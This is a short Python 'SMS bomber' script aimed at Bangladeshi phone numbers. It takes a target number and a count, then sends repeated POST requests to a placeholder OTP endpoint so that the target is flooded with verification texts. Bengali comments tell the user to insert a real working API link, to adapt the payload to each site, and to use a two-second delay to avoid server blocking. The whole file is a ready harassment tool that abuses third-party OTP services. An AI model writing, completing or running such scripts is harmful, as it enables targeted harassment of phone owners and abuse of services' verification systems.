import requests
import time

print("--- BD Custom Bomber ---")
number = input("Target Number (Without +88): ")
amount = int(input("Amount of SMS: "))

# বাংলাদেশের একটি ডামি API লিঙ্ক (এখানে কার্যকর API লিঙ্ক বসাতে হবে)
api_url = "https://example-bd-site.com/api/otp" 

for i in range(amount):
    try:
        # এটি বিভিন্ন ওয়েবসাইটের ডাটা ফরম্যাট অনুযায়ী পাল্টাতে হয়
        data = {"phone": number} 
        requests.post(api_url, data=data)
        print(f"[{i+1}] SMS Sent to {number}")
        time.sleep(2) # সার্ভার ব্লক এড়াতে ২ সেকেন্ড গ্যাপ
    except:
        print("Error sending SMS!")

print("Task Completed!")
